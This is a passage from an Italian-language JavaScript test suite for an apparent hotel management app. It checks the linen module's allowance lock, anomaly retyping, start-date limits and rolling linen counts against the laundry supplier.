  _bia=prima;_biaHotel=ph;_giac=pg;_biaStoMese=sm;
})();
// Nei controlli `esc` esiste comunque (la copia della Galleria ne dichiara una globale):
// la prova del pannello qui sopra non puo' accorgersi se manca. Si guarda il codice.
ok('il pannello della dotazione dichiara il suo esc', /(const|var) esc=_esc/.test(String(_biaDotPannello)), true);
ok('il conteggio a scorrere dichiara il suo esc', /(const|var) esc=_esc/.test(String(_biaContaPannello)), true);
(function(){
  // Nascosto ai colleghi e col lucchetto (12/11/2026).
  var prima=_bia,pg=_giac,sm=_biaStoMese,ps=_biaDotSblocco,V='Lenzuolo matrimoniale';
  var Q=function(n){var q=_biaVuote();q[V]=n;return q;};
  _bia={consumi:[],giri:[{id:'a',hotel:'sa',data:'24/09/2026',consegnato:Q(42),ricevuto:Q(60)},{id:'b',hotel:'sa',data:'26/09/2026',consegnato:Q(49),ricevuto:Q(30)}]};
  _giac={movimenti:[{id:'m',hotel:'sa',data:'06/09/2026',tipo:'conteggio',q:(function(){var o={};o[V]=30;return o;})()}],tipologie:null};
  _biaStoMese='2026-09';
  // Dal 21/11/2026 sera visibile su tutti i PC, senza PIN (il PIN del QM durò poche ore).
  _biaDotSblocco=false;
  var chiuso='';try{chiuso=_biaDotPannello('sa');}catch(e){chiuso='ERRORE '+e.message;}
  ok('col lucchetto niente caselle',              /<input type="number"/.test(chiuso), false);
  ok('col lucchetto c\'e\' "Modifica"',           /🔒 Modifica/.test(chiuso), true);
  biaSetDot(V,'contratto','5');
  ok('col lucchetto non si scrive niente',        _bia.dotazione===undefined&&_biaDotCampo('sa',V,'contratto')===200, true);
  _biaDotSblocco=true;
  var aperto='';try{aperto=_biaDotPannello('sa');}catch(e){aperto='ERRORE '+e.message;}
  ok('sbloccato: le caselle ci sono',             /<input type="number"/.test(aperto), true);
  ok('la dotazione si vede su tutti i PC, senza PIN', /h\+=_biaContaSi\(_biaHotel\)\?_biaContaPannello\(_biaHotel\):_biaDotPannello\(_biaHotel\)/.test(String(biaRenderConteggio)) && !/Lucchetto|_biaDotVisibile/.test(String(biaRenderConteggio)), true);
  ok('entrando nella pagina si richiude',         /_biaDotSblocco=false/.test(String(biaLoad)), true);
  _bia=prima;_giac=pg;_biaStoMese=sm;_biaDotSblocco=ps;
})();

sez('Consumo Biancheria: i numeri fuori dal normale si riscrivono (12/11/2026)');
(function(){
  var prima=_bia,ph=_biaHotel,vero=document.getElementById,pr=_biaRiscrivi,prR=_biaRiscriviR;
  var Q=function(o){var q=_biaVuote();for(var k in o)q[k]=o[k];return q;};
  var pad=function(n){return(n<10?'0':'')+n;};
  // 20 giorni normali a ottobre: 15 matrimoniali, 2 singole, 30 federe, 25 teli.
  var cons=[];for(var d=1;d<=20;d++)cons.push({id:'c'+d,hotel:'sa',data:pad(d)+'/10/2026',q:Q({'Lenzuolo matrimoniale':15,'Lenzuolo singolo':d===5?12:2,'Federa':30,'Telo doccia':25})});
  _biaHotel='sa';
  _bia={consumi:cons,giri:[{id:'g1',hotel:'sa',data:'20/10/2026',consegnato:Q({'Telo doccia':80,'Federa':134}),ricevuto:Q({'Telo doccia':80,'Federa':130})}]};
  var A=function(o){return _biaAnomalieConsumi('sa','21/10/2026',Q(o)).map(function(a){return a.v;}).join(',');};
  var norm={'Lenzuolo matrimoniale':15,'Lenzuolo singolo':2,'Federa':30,'Telo doccia':25};
  ok('un giorno normale passa',                  A(norm), '');
  ok('140 federe (max 30) si ferma',             A({'Lenzuolo matrimoniale':15,'Federa':140}), 'Federa');
  ok('40 federe con 20 lenzuola passa',          A({'Lenzuolo matrimoniale':20,'Federa':40}), '');
  ok('federe fuori proporzione si ferma',        A({'Lenzuolo matrimoniale':10,'Federa':40}), 'Federa');
  ok('24 singole (max 12) passa: margine +15',   A({'Lenzuolo matrimoniale':15,'Lenzuolo singolo':24,'Federa':30}), '');
  ok('con poco storico non si giudica lo storico', _biaAnomalieConsumi('bh','21/10/2026',Q({'Telo doccia':900})).length, 0);
  var P=function(o){return _biaAnomaliePortato('sa','22/10/2026',Q(o)).map(function(a){return a.v;}).join(',');};
  ok('portato 500 teli (doveva 80) si ferma',    P({'Telo doccia':500,'Federa':134}), 'Telo doccia');
  ok('portato 90 teli passa',                    P({'Telo doccia':90,'Federa':134}), '');
  ok('portato 5 federe (doveva 134) si ferma',   P({'Telo doccia':80,'Federa':5}), 'Federa');
  ok('portato 100 federe passa',                 P({'Telo doccia':80,'Federa':100}), '');
  // La riscrittura.
  var an=[{v:'Federa',val:140,msg:'x'}];
  var r1=_biaVerificaRiscrittura({k:'',voci:{},msg:[]},'sa|21/10/2026',{'Federa':140},an);
  ok('prima volta: non si salva',                r1.ok+' '+r1.stato.voci.Federa, 'false 140');
  var r2=_biaVerificaRiscrittura(r1.stato,'sa|21/10/2026',{'Federa':null},an);
  ok('casella lasciata vuota: non si salva',     r2.ok, false);
  var r3=_biaVerificaRiscrittura(r1.stato,'sa|21/10/2026',{'Federa':140},an);
  ok('riscritto uguale: si salva',               r3.ok, true);
  var r4=_biaVerificaRiscrittura(r1.stato,'sa|22/10/2026',{'Federa':140},an);
  ok('la conferma non vale per un altro giorno', r4.ok, false);
  var r5=_biaVerificaRiscrittura(r1.stato,'sa|21/10/2026',{'Federa':14},[]);
  ok('corretto in un numero normale: si salva',  r5.ok, true);
  // Il giro completo, con la pagina finta.
  var campi={'bia-cons-data':'2026-10-21'};
  BIA_VOCI.forEach(function(v,i){campi['bia-c-'+i]=String(norm[v]||0);});
  var iF=BIA_VOCI.indexOf('Federa');campi['bia-c-'+iF]='140';
  document.getElementById=function(id){return id in campi?{value:campi[id]}:null;};
  _biaRiscrivi={k:'',voci:{},msg:[]};
  var trova=function(){return _bia.consumi.filter(function(c){return c.data==='21/10/2026';})[0];};
  try{biaSalvaConsumi();}catch(e){}
  ok('140 federe: non salvato',                  !!trova(), false);
  campi['bia-c-'+iF]='';
  try{biaSalvaConsumi();}catch(e){}
  ok('casella vuota non vale zero: non salvato', !!trova(), false);
  campi['bia-c-'+iF]='140';
  try{biaSalvaConsumi();}catch(e){}
  ok('riscritto: salvato con 140',               trova()&&trova().q.Federa, 140);
  document.getElementById=vero;
  ok('la casella in attesa nasce vuota e rossa', /v in rsc\?'':/.test(String(biaRender))&&/v in rsc\?'2px solid var\(--red\)'/.test(String(biaRender)), true);
  ok('lo stesso per Ha portato',                 /v in rscR\?'':ric/.test(String(biaRender)), true);
  _bia=prima;_biaHotel=ph;_biaRiscrivi=pr;_biaRiscriviR=prR;
})();

sez('Biancheria: nessun conteggio prima del 01/09/2026 (12/11/2026)');
(function(){
  var prima=_bia,spento=BIA_INIZIO_MINIMO,spentoH=BIA_INIZIO_MINIMO_H;
  BIA_INIZIO_MINIMO=_BIA_MIN_VERO;BIA_INIZIO_MINIMO_H=_BIA_MIN_H_VERO;   // i limiti veri, solo qui
  var Q=function(n){var q=_biaVuote();q.Federa=n;return q;};
  ok('il limite e\' il 01/09/2026',              BIA_INIZIO_MINIMO, '01/09/2026');
  // Caso vero: consegne di agosto rimaste senza «Ha portato», data d'inizio 01/08.
  _bia={consumi:[],inizio:{sa:'01/08/2026'},giri:[
    {id:'a1',hotel:'sa',data:'20/08/2026',consegnato:Q(50),ricevuto:_biaVuote()},
    {id:'a2',hotel:'sa',data:'29/08/2026',consegnato:Q(40),ricevuto:_biaVuote()},
    {id:'s1',hotel:'sa',data:'01/09/2026',consegnato:Q(30),ricevuto:Q(35)},
    {id:'s2',hotel:'sa',data:'03/09/2026',consegnato:Q(20),ricevuto:Q(25)}]};
  ok('SoulArt: 01/08 scritto vale 05/09',         _biaInizioTxt('sa'), '05/09/2026');
  ok('Boutique: senza data scritta dal 05/09',     _biaInizioTxt('bh'), '05/09/2026');   // 15/11/2026, come il SoulArt
  var b=_biaBuchi('sa',new Date(2026,8,4));
  ok('l\'avviso non elenca piu\' agosto',         b.senzaPortato.join(','), '');
  ok('agosto e 01-03/09 fuori dal conto al SoulArt', [0,2,3].map(function(i){return _biaNelConto(_bia.giri[i]);}).join(' '), 'false false false');
  ok('al Boutique il 01/09 non conta piu\'',       _biaNelConto({hotel:'bh',data:'01/09/2026'}), false);
  ok('al Boutique il 05/09 conta',                _biaNelConto({hotel:'bh',data:'05/09/2026'}), true);
  ok('il SoulArt non scende sotto il 05/09',      (_bia.inizio.sa='03/09/2026', _biaInizioTxt('sa')), '05/09/2026');
  ok('una data piu\' recente vale',               (_bia.inizio.sa='08/09/2026', _biaInizioTxt('sa')), '08/09/2026');
  _bia=prima;BIA_INIZIO_MINIMO=spento;BIA_INIZIO_MINIMO_H=spentoH;
})();

// ── Consumi di agosto tolti (15/11/2026): "ad agosto non ho contato i consumi" ──
//    Si tolgono i consumi, MAI le consegne, e nessun avviso «Riallinea» deve accendersi:
//    premuto, azzererebbe il sacco del 29/08 Boutique e sposterebbe il saldo.
sez('Biancheria: consumi di agosto tolti, consegne e saldo intatti (15/11/2026)');
(function(){
  var prima=_bia,spento=BIA_INIZIO_MINIMO,spentoH=BIA_INIZIO_MINIMO_H;
  BIA_INIZIO_MINIMO=_BIA_MIN_VERO;BIA_INIZIO_MINIMO_H=_BIA_MIN_H_VERO;
  var Q=function(n){var q=_biaVuote();q.Federa=n;return q;};
  var C=function(id,d,n){return {id:id,hotel:'bh',data:d,q:Q(n)};};
  _bia={consumi:[C('c27','27/08/2026',20),C('c28','28/08/2026',20),C('c29','29/08/2026',10),
                 C('c30','30/08/2026',10),C('c31','31/08/2026',10),C('c01','01/09/2026',15),
                 C('c02','02/09/2026',15),{id:'s31',hotel:'sa',data:'31/08/2026',q:Q(9)}],
        giri:[{id:'g29',hotel:'bh',data:'29/08/2026',consegnato:Q(40),daiConsumi:Q(40),ricevuto:Q(40)},
              {id:'g01',hotel:'bh',data:'01/09/2026',consegnato:Q(30),daiConsumi:Q(30),ricevuto:Q(35)},
              {id:'g03',hotel:'bh',data:'03/09/2026',consegnato:Q(30),daiConsumi:Q(30),ricevuto:Q(25)},
              {id:'g05',hotel:'bh',data:'05/09/2026',consegnato:Q(0),daiConsumi:Q(0),ricevuto:Q(30)}]};
  var saldo0=_biaSaldo('bh').Federa;
  ok('tolti i 6 consumi di agosto (tutte e due le strutture)', _biaTogliConsumiPrimaInizio(), 6);
  ok('restano solo quelli di settembre',          _bia.consumi.map(function(c){return c.id;}).join(','), 'c01,c02');
  ok('segnati come rimossi (non tornano dalla fusione)', ['c27','c31','s31'].every(function(id){return (_bia._rimossi||[]).indexOf(id)>=0;}), true);
  ok('le consegne restano tutte',                 _bia.giri.length, 4);
  ok('il sacco del 29/08 non cambia',             _bia.giri[0].consegnato.Federa, 40);
  ok('il sacco del 01/09 non cambia',             _bia.giri[1].consegnato.Federa, 30);
  ok('nessun «Riallinea» acceso',                 _bia.giri.filter(function(g){return _biaScostamento(g);}).length, 0);
  ok('il saldo del Boutique non si muove',        _biaSaldo('bh').Federa, saldo0);
  ok('una consegna tutta di settembre non e\' toccata', _bia.giri[2].daiConsumi.Federa, 30);
  ok('la seconda volta non toglie niente',        _biaTogliConsumiPrimaInizio(), 0);
  ok('biaLoad la chiama',                         /_biaTogliConsumiPrimaInizio\(\)\)\{await _biaSave\(\)/.test(String(biaLoad)), true);
  _bia=prima;BIA_INIZIO_MINIMO=spento;BIA_INIZIO_MINIMO_H=spentoH;
})();

// ── Conteggio a scorrere (15/11/2026): solo SoulArt, ancorato a una conta vera ──
//    da Raimondo = contratto − in albergo; poi + sporco dato − pulito portato a ogni
//    consegna DOPO la conta; alla conta seguente: contati contro previsti.
sez('Biancheria: conteggio a scorrere del SoulArt (15/11/2026)');
(function(){
  var resiPrima=_resi;_resi={righe:[],ritiri:[],tipologie:null};   // i resi di altri controlli non entrano qui
  var prima=_bia,spento=BIA_INIZIO_MINIMO,spentoH=BIA_INIZIO_MINIMO_H;
  BIA_INIZIO_MINIMO=_BIA_MIN_VERO;BIA_INIZIO_MINIMO_H=_BIA_MIN_H_VERO;
  var Q=function(n){var q=_biaVuote();q.Federa=n;return q;};
  var P=function(l,c,d,s){return {letti:l,carrelli:c,deposito:d,sporco:s};};
  _bia={consumi:[{id:'cc1',hotel:'sa',data:'10/11/2026',q:Q(20)},{id:'cc2',hotel:'sa',data:'14/11/2026',q:Q(20)}],dotazione:{sa:{Federa:{contratto:200,allestimento:88}}},giri:[
    {id:'g10',hotel:'sa',data:'10/11/2026',consegnato:Q(50),ricevuto:Q(45)},
    {id:'g12',hotel:'sa',data:'12/11/2026',consegnato:Q(40),ricevuto:Q(35)},
    {id:'g14',hotel:'sa',data:'14/11/2026',consegnato:Q(30),ricevuto:Q(40)}],
    conte:[{id:'k1',hotel:'sa',data:'10/11/2026',q:{Federa:P(88,12,50,20)}}]};
  var c=_bia.conte[0];
  ok('SoulArt e Boutique, non la Galleria',       [_biaContaSi('sa'),_biaContaSi('bh'),_biaContaSi('ar'),_biaContaSi('sb')].join(' '), 'true true false false');
  ok('in albergo = letti+carrelli+deposito+sporco', _biaContaInAlbergo(c,'Federa'), 170);
  var s=_biaContaScorri('sa','Federa',c,null);
  ok('alla conta: contratto − in albergo',        s.allaConta, 30);
  ok('la consegna del giorno della conta non scorre', s.passi.map(function(p){return p.data;}).join(','), '12/11/2026,14/11/2026');
  ok('scorre: 30 +40 −35 +30 −40',                s.daRaimondo, 25);
  ok('un posto non contato non vale zero',        _biaContaInAlbergo({q:{Federa:{letti:88,carrelli:12,deposito:'',sporco:20}}},'Federa'), null);
  ok('senza contratto niente conto',              _biaContaScorri('sa','Telo doccia',{data:'10/11/2026',q:{'Telo doccia':P(1,1,1,1)}},null), null);
  _bia.giri[1].ricevuto=_biaVuote();
  var f=_biaContaScorri('sa','Federa',c,null);
  ok('«Ha portato» mancante ferma il conto',      [f.ferma,f.daRaimondo].join(' '), '12/11/2026 ');
  _bia.giri[1].ricevuto=Q(35);
  var c2={id:'k2',hotel:'sa',data:'14/11/2026',q:{Federa:P(88,10,57,20)}};
  var ver=_biaContaVerifica('sa','Federa',c,c2);
  ok('verifica: previsti in albergo 200 − 25',    ver.previsti, 175);
  ok('verifica: tornano',                         ver.differenza, 0);
  c2.q.Federa.deposito=52;
  ok('verifica: 5 in meno del previsto',          _biaContaVerifica('sa','Federa',c,c2).differenza, -5);
  ok('sotto zero non e\' un errore (pezzi in piu\')', _biaContaAvviso(-3,200), null);
  ok('oltre il contratto si segnala',             !!_biaContaAvviso(201,200), true);
  ok('un numero normale no',                      _biaContaAvviso(25,200), null);
  ok('bozza a meta\' non si salva',               _biaContaIncomplete({Federa:{letti:5,carrelli:''},Scendibagno:P(1,1,1,1)}).join(','), 'Federa');
  var n=_biaContaRegistra('sa','15/11/2026',{Federa:P(80,'5',60,20),Scendibagno:{}});
  ok('salvata: solo le voci complete, numeri interi', JSON.stringify(n.q), '{"Federa":{"letti":80,"carrelli":5,"deposito":60,"sporco":20}}');
  var n2=_biaContaRegistra('sa','15/11/2026',{Federa:P(81,5,60,20)});
  ok('stessa data: sostituisce e lascia traccia', [n2.id===n.id,n2.q.Federa.letti,n2.edits.length,_bia.conte.length].join(' '), 'true 81 1 2');
  ok('il riepilogo parte dall\'ultima conta',    _biaContaRiepilogo('sa','Federa').conta.data, '15/11/2026');
  var html=''; try{html=_biaContaPannello('sa');}catch(e){html='ERRORE '+e.message;}
  ok('il pannello si disegna',                    /Conteggio a scorrere/.test(html), true);
  // Correggere una conta: i numeri tornano nelle caselle, con la sua data; salvando si sostituisce.
  ok('allestimento SoulArt: 50 matr., 6 singole, 96 federe, 51 teli, 25 scendibagno',
     ['Lenzuolo matrimoniale','Lenzuolo singolo','Federa','Telo doccia','Asciugamano viso','Asciugamano bidet','Scendibagno'].map(function(v){return BIA_DOT_DEFAULT.sa[v].allestimento;}).join(' '), '50 6 96 51 51 51 25');
  ok('titolo: Conteggi registrati',               />Conteggi registrati</.test(html)&&!/>Conte registrate</.test(html), true);
  ok('ogni conta ha «modifica»',                  /biaContaModifica\('/.test(html), true);
  ok('modifica ed elimina: due pulsanti con bordo', /biaContaModifica\('[^"]*'\)" style="[^"]*border:1px solid var\(--border\)[^"]*">Modifica<\/button><button onclick="biaContaElimina\('[^"]*'\)" style="[^"]*border:1px solid[^"]*">Elimina</.test(html), true);
  var rd=biaRender;biaRender=function(){};
  try{biaContaModifica(n2.id);}finally{biaRender=rd;}
  ok('modifica: numeri e data della conta',       [_biaContaModifica,_biaContaBozza.Federa.letti,_biaContaBozza.Federa.deposito].join(' '), '15/11/2026 81 60');
  _biaContaBozza.Federa.letti=79;
  ok('la bozza e\' una copia, la conta non cambia', n2.q.Federa.letti, 81);
  var html2=_biaContaPannello('sa');
  ok('il titolo dice cosa si corregge',           /Correggi il conteggio del 15\/11\/2026/.test(html2)&&/id="bia-conta-data"[^>]*value="2026-11-15"[^>]*disabled/.test(html2), true);
  _biaContaRegistra('sa',_biaContaModifica,_biaContaBozza);
  ok('salvata: sostituita, con traccia',          [n2.q.Federa.letti,n2.edits.length,_bia.conte.length].join(' '), '79 2 2');
  _biaContaBozza={};_biaContaModifica=null;
  ok('conte registrate: dove stanno i pezzi, incolonnati', /sui letti<\/td><td[^>]*text-align:right;"><strong[^>]*>81<\/strong><\/td><\/tr>[\s\S]*?carrelli<\/td><td[^>]*><strong[^>]*>5<[\s\S]*?deposito<\/td><td[^>]*><strong[^>]*>60<[\s\S]*?sporchi<\/td><td[^>]*><strong[^>]*>20</.test(html), true);
  ok('conte registrate: niente «su N», solo il valore', /su 88/.test(html), false);
  ok('conte registrate: intestazioni corte',     /<th[^>]*>Matrimoniali<\/th>[\s\S]*<th[^>]*>Tappetini<\/th>/.test(html), true);
  ok('lenzuola e federe: sui letti',             _biaContaPostoNome('Lenzuolo matrimoniale','letti')+'|'+_biaContaPostoNome('Federa','letti'), 'sui letti|sui letti');
  ok('asciugamani e scendibagno: nei bagni',     _biaContaPostoNome('Telo doccia','letti')+'|'+_biaContaPostoNome('Scendibagno','letti'), 'nei bagni|nei bagni');
  ok('SoulArt: conteggio al posto della Dotazione', /_biaContaSi\(_biaHotel\)\?_biaContaPannello\(_biaHotel\):_biaDotPannello\(_biaHotel\)/.test(String(biaRenderConteggio)), true);
  ok('SoulArt: niente piu\' «Pezzi non rientrati»', /_biaStoSaldo&&!_biaContaSi\(hS\)/.test(String(biaRender)), true);
  ok('report: niente «Cumulato» al SoulArt',      /_biaContaSi\(k\)\?'':'<th class="r">Cumulato<\/th>'/.test(String(biaPrintAndamento)), true);
  // Storico del SoulArt: quanti pezzi ha Raimondo, in tutto e dopo ogni consegna (15/11/2026).
  _bia.conte=[{id:'k1',hotel:'sa',data:'10/11/2026',q:{Federa:P(88,12,50,20)}}];
  var tt=_biaContaTotali('sa');
  ok('storico: da Raimondo ora 25',               tt.ora, 25);
  ok('storico: all\'ultima conta erano 30',        [tt.alla,tt.ultima].join(' '), '30 10/11/2026');
  ok('le tipologie senza contratto restano fuori', tt.senza, BIA_VOCI_GIRO.length-1);
  ok('dopo la consegna del giorno della conta: 30', (_biaContaDopo('sa','10/11/2026')||{}).tot, 30);
  ok('dopo il 12/11: 30 +40 −35 = 35',            (_biaContaDopo('sa','12/11/2026')||{}).tot, 35);
  ok('dopo il 14/11: 25',                         (_biaContaDopo('sa','14/11/2026')||{}).tot, 25);
  ok('senza nessuna consegna quel giorno: niente', _biaContaDopo('sa','08/11/2026'), null);
  // Prima della conta si riavvolge: conta il 12/11 (dopo il passaggio) → alla conta 200−(80+10+60+20)=30.
  _bia.conte=[{id:'k3',hotel:'sa',data:'12/11/2026',q:{Federa:P(80,10,60,20)}}];
  ok('riavvolto: dopo il 10/11 = 30 −(40−35) = 25', (_biaContaDopo('sa','10/11/2026')||{}).tot, 25);
  ok('il giorno della conta vale la conta: 30',   (_biaContaDopo('sa','12/11/2026')||{}).tot, 30);
  ok('dopo la conta si va avanti: 30 +30 −40 = 20', (_biaContaDopo('sa','14/11/2026')||{}).tot, 20);
  _bia.giri[1].ricevuto=_biaVuote();
  ok('riavvolgendo, «Ha portato» mancante: niente', _biaContaDopo('sa','10/11/2026'), null);
  _bia.giri[1].ricevuto=Q(35);
  _bia.conte=[{id:'k1',hotel:'sa',data:'10/11/2026',q:{Federa:P(88,12,50,20)}}];
  _bia.giri[1].ricevuto=_biaVuote();
  ok('conto fermo: niente numero dopo',           _biaContaDopo('sa','14/11/2026'), null);
  ok('conto fermo: il totale lo dice',            _biaContaTotali('sa').ferma, '12/11/2026');
  _bia.giri[1].ricevuto=Q(35);
  // Etichette: al SoulArt un pezzo non riportato resta a Raimondo, non e' perso.
  ok('SoulArt: riportati su dovuti, il resto dopo', _biaEsitoConsegna({registrato:true,portato:39,dovuto:50,delta:-11},true).txt, 'Riportati 39 su 50 · 11 arrivano dopo');
  ok('SoulArt: in piu\' dai giri prima',          _biaEsitoConsegna({registrato:true,portato:58,dovuto:50,delta:8},true).txt, 'Riportati 58 su 50 · 8 dai giri prima');
  ok('SoulArt: niente rosso ne\' ambra',          /red|amber/.test(_biaEsitoConsegna({registrato:true,portato:39,dovuto:50,delta:-11},true).col), false);
  ok('SoulArt: niente parole da ammanco',          /[Mm]anca|restano a Raimondo/.test(_biaEsitoConsegna({registrato:true,portato:39,dovuto:50,delta:-11},true).txt), false);
  ok('Boutique: resta «Mancano»',                 _biaEsitoConsegna({registrato:true,dovuto:50,delta:-11},false).txt, 'Mancano 11 pezzi');
  var box={innerHTML:''},vero=document.getElementById,ph=_biaHotel,pa=_biaStoAperto,pm=_biaStoMese;
  document.getElementById=function(id){return id==='bia-content'?box:null;};
  try{_biaHotel='sa';_biaStoAperto=true;_biaStoMese='2026-11';biaRender();}finally{document.getElementById=vero;_biaHotel=ph;_biaStoAperto=pa;_biaStoMese=pm;}
  // All'appello: conta del 10/11 (170 in albergo) + distinta del 10/11 (50) = 220 su 200 di contratto.
  var ap=_biaContaAppello('sa',_bia.conte[0]);
  ok('in lavanderia = distinta del giorno della conta', [ap.distinta,ap.voci.Federa.dist].join(' '), '10/11/2026 50');
  ok('contratto − (albergo + distinta)',           ap.voci.Federa.diff, -20);
  // Lo sporco in albergo viene dai consumi dal giorno della distinta alla conta, non dalla conta.
  _bia.consumi[0].q=Q(35);
  var ap2=_biaContaAppello('sa',_bia.conte[0]);
  ok('sporco dai consumi (35), non dalla conta (20)', [ap2.voci.Federa.pulito,ap2.voci.Federa.sporco,ap2.voci.Federa.diff].join(' '), '150 35 -35');
  _bia.consumi[0].q=Q(20);
  // Dal 16/11/2026 lo storico mostra la stima A OGGI: scorta 62 −20 (consumi 14/11) +35 +40
  // (portati 12 e 14/11) = 117; sporco dal 14/11 = 20; lavanderia = distinta del 14/11 = 30.
  ok('nello storico: stima a oggi',               /Scorta <strong[^>]*>117<[\s\S]*Sporco <strong[^>]*>20<[\s\S]*Lavanderia <strong[^>]*>30</.test(box.innerHTML)&&/Stima a oggi/.test(box.innerHTML), true);
  ok('in piu\' del contratto: va bene',           /in più \(va bene\): federe 55/.test(box.innerHTML), true);
  ok('e non c\'e\' niente da ritrovare',             /Nessun pezzo da ritrovare/.test(box.innerHTML), true);
  ok('su ogni consegna la sua distinta',          /in lavanderia \(distinta\): <strong[^>]*>40</.test(box.innerHTML), true);
  // Con due conte: il giudizio vero (10/11 → 14/11: previsti 175, contati 170).
  _bia.conte.push({id:'k5',hotel:'sa',data:'14/11/2026',q:{Federa:P(88,10,52,20)}});
  ok('due conte: ammanco vero di 5',              (_biaContaTotali('sa').ver||{}).diff, -5);
  // Conta dopo l'ultima consegna: distinta del 14/11 (30). Contati 170 + 30 = 200 → tutti.
  ok('conta del 14/11: tutti all\'appello',        _biaContaAppello('sa',_bia.conte[1]).voci.Federa.diff, 0);
  var c3={id:'k6',hotel:'sa',data:'15/11/2026',q:{Federa:P(80,10,44,20)}};
  ok('8 in meno: da ritrovare',                   _biaContaAppello('sa',c3).voci.Federa.diff, 8);
  ok('il giorno senza consumi si nomina',         _biaContaAppello('sa',c3).senzaConsumi.join(','), '15/11/2026');
  // Teoria del QM: sui letti vale l'allestimento, non i letti contati (80 contati, allestite 88).
  var a3=_biaContaAppello('sa',c3).voci.Federa;
  ok('letti = allestimento, scorta = carrelli + deposito', [a3.letti,a3.scorta].join(' '), '88 54');
  // Resi come inidonei: nel sacco (aperti) o gia' ritirati da Raimondo. Contano come trovati.
  _resi={righe:[{id:'r1',hotel:'sa',data:'02/11/2026',tipologia:'Federa',qta:5,ritiroId:'x'},
                {id:'r2',hotel:'sa',data:'13/11/2026',tipologia:'Federa',qta:3,ritiroId:null},
                {id:'r3',hotel:'bh',data:'13/11/2026',tipologia:'Federa',qta:9,ritiroId:null},
                {id:'r4',hotel:'sa',data:'16/11/2026',tipologia:'Federa',qta:7,ritiroId:null},
                {id:'r5',hotel:'sa',data:'13/11/2026',tipologia:'Asciugamano corpo',qta:2,ritiroId:null}],ritiri:[],tipologie:null};
  var rv=_biaResiVoce('sa','Federa',_biaParse('15/11/2026'));
  ok('resi: ritirati e nel sacco, solo SoulArt, fino alla conta', [rv.dato,rv.aperto].join(' '), '5 3');
  ok('resi: «Asciugamano corpo» e\' il telo doccia', _biaResiVoce('sa','Telo doccia',null).aperto, 2);
  ok('8 da ritrovare, ma 8 erano resi: tutti',     _biaContaAppello('sa',c3).voci.Federa.diff, 0);
  _resi=resiPrima;
  _bia.conte.pop();
  _bia=prima;BIA_INIZIO_MINIMO=spento;BIA_INIZIO_MINIMO_H=spentoH;
})();

// ── Conteggio a scorrere DINAMICO (16/11/2026): la fotografia del conteggio portata a oggi ──
sez('Biancheria: conteggio a scorrere dinamico, stima a oggi (16/11/2026)');
(function(){
  var resiPrima=_resi,prima=_bia,spento=BIA_INIZIO_MINIMO,spentoH=BIA_INIZIO_MINIMO_H;
  BIA_INIZIO_MINIMO=_BIA_MIN_VERO;BIA_INIZIO_MINIMO_H=_BIA_MIN_H_VERO;
  _resi={righe:[],ritiri:[],tipologie:null};
  var Q=function(n){var q=_biaVuote();q.Federa=n;return q;};
  // Conteggio il 10/11 dopo il giro: letti 88, scorta 12+50, sporco dai consumi del 10 (20),
  // lavanderia 50 → 220 su 200: 20 in piu'. Poi consumi 11-13 e il giro del 12/11, che
  // ritira i consumi del 10 e 11 (35) e riporta i 50 della distinta prima.
  _bia={consumi:[{id:'d10',hotel:'sa',data:'10/11/2026',q:Q(20)},{id:'d11',hotel:'sa',data:'11/11/2026',q:Q(15)},
                 {id:'d12',hotel:'sa',data:'12/11/2026',q:Q(10)},{id:'d13',hotel:'sa',data:'13/11/2026',q:Q(12)}],
        dotazione:{sa:{Federa:{contratto:200,allestimento:88}}},
        giri:[{id:'g10',hotel:'sa',data:'10/11/2026',consegnato:Q(50),ricevuto:Q(50)},
              {id:'g12',hotel:'sa',data:'12/11/2026',consegnato:Q(35),ricevuto:Q(50)}],
        conte:[{id:'k1',hotel:'sa',data:'10/11/2026',q:{Federa:{letti:88,carrelli:12,deposito:50,sporco:20}}}]};
  var c=_bia.conte[0],il13=_biaParse('13/11/2026');
  var fermo=_biaContaAppello('sa',c),din=_biaContaAppello('sa',c,il13);
  ok('senza data: la fotografia del conteggio',    [fermo.dinamico,fermo.voci.Federa.scorta,fermo.voci.Federa.diff].join(' '), 'false 62 -20');
  ok('a oggi: scorta 62 −37 consumi +50 portati',  din.voci.Federa.scorta, 75);
  ok('a oggi: sporco dal giro del 12/11 (10+12)',   din.voci.Federa.sporco, 22);
  ok('a oggi: lavanderia = distinta del 12/11',     [din.distinta,din.voci.Federa.dist].join(' '), '12/11/2026 35');
  ok('tutto registrato: il conto non si muove',     din.voci.Federa.diff, -20);
  ok('dice fino a quando e da quale conteggio',     [din.dinamico,din.fino,din.conta].join(' '), 'true 13/11/2026 10/11/2026');
  _bia.giri[1].ricevuto=Q(45);
  ok('Raimondo porta 5 in meno: 5 si spostano',     _biaContaAppello('sa',c,il13).voci.Federa.diff, -15);
  _bia.giri[1].ricevuto=_biaVuote();
  ok('«Ha portato» mancante si nomina',            _biaContaAppello('sa',c,il13).senzaPortato.join(','), '12/11/2026');
  _bia.giri[1].ricevuto=Q(50);
  _bia.consumi=_bia.consumi.filter(function(z){return z.id!=='d11';});
  ok('un giorno senza consumi si nomina',          _biaContaAppello('sa',c,il13).senzaConsumi.join(','), '11/11/2026');
  _bia.consumi.push({id:'d11',hotel:'sa',data:'11/11/2026',q:Q(15)});
  // Un reso dopo il conteggio: il pezzo esce dalla scorta ed entra nei resi, il conto non cambia.
  _resi={righe:[{id:'r1',hotel:'sa',data:'11/11/2026',tipologia:'Federa',qta:3,ritiroId:null}],ritiri:[],tipologie:null};
  var dr=_biaContaAppello('sa',c,il13).voci.Federa;
  ok('reso dopo il conteggio: dalla scorta ai resi', [dr.scorta,dr.resoAperto,dr.diff].join(' '), '72 3 -20');
  ok('una data prima del conteggio non lo sposta', _biaContaAppello('sa',c,_biaParse('01/11/2026')).dinamico, false);
  ok('il riquadro e lo storico stimano a oggi',    /_biaContaAppello\(h,r\.conta,_biaOggi\(\)\)/.test(String(_biaContaPannello))&&/_biaContaAppello\(hS,conteS\[conteS\.length-1\],_biaOggi\(\)\)/.test(String(biaRender)), true);
  _resi=resiPrima;_bia=prima;BIA_INIZIO_MINIMO=spento;BIA_INIZIO_MINIMO_H=spentoH;
})();

// ── Frecce ‹ › sulle date del Consumo Biancheria (14/11/2026) ──
//    I consumi vanno un giorno alla volta e non oltre oggi; la consegna salta solo fra i
//    giorni del giro (mar/gio/sab). 10/11/2026 e' un martedi'.
sez('Consumo Biancheria: frecce sulle date');
(function(){
  var campi={'bia-cons-data':{value:''},'bia-giro-data':{value:''}},vero=document.getElementById,ren=biaRender,disegni=0;
  document.getElementById=function(id){return campi[id]||null;};
  biaRender=function(){disegni++;};
  try{
